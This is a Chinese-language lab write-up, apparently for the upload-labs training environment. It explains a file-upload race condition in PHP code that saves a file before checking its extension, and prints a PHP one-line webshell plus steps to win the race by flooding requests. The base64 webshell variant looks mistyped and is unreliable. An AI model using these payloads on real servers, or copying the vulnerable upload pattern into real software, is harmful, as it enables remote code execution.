```php
$is_upload = false;
$msg = null;

if(isset($_POST['submit'])){
    $ext_arr = array('jpg','png','gif');
    $file_name = $_FILES['upload_file']['name'];
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $file_ext = substr($file_name,strrpos($file_name,".")+1);
    $upload_file = UPLOAD_PATH . '/' . $file_name;

    if(move_uploaded_file($temp_file, $upload_file)){
        if(in_array($file_ext,$ext_arr)){
             $img_path = UPLOAD_PATH . '/'. rand(10, 99).date("YmdHis").".".$file_ext;
             rename($upload_file, $img_path);
             $is_upload = true;
        }else{
            $msg = "只允许上传.jpg|.png|.gif类型文件！";
            unlink($upload_file);
        }
    }else{
        $msg = '上传出错！';
    }
}
```
存在竞争：先存一个临时文件、再存到服务器
文件先到服务器 再到后端判断请求
原理：卡时间差 上传一大堆 看某个是否能成功
小马、大马的区别：一般写的一句话木马都属于小马，大马的话内容很多 蚁剑测试时用的就是大马->大马连接小马
步骤：
1.生成小马语句
`<?php fputs(fopen('shell.php','w'),'<?php @eval($_POST["a"])?>');?>`
`<?php`
`$a='PD9waHagQGV2YWoKF9QT1NUWydhj19pOz8+';`
`$myfile=fopen("shell.php",'w');`
 `fwrite($myfile,base64_decode($a));`
  `fclose(@myfile);`
`?>`
base64编码后写入
本关步骤：先写一句话木马，生成小马
将这个木马上传上去，抓包
抓包后发到攻击器里
没有参数的话随便构造一个在gET部分就行 然后让一直传送
再弄一个接收的 抓到包里 还是一样放到攻击部分（http:upload-labs/upload/up.php）
然后一直攻击 有概率可以成功 
因为时占进程 所以得一直尝试才能成功

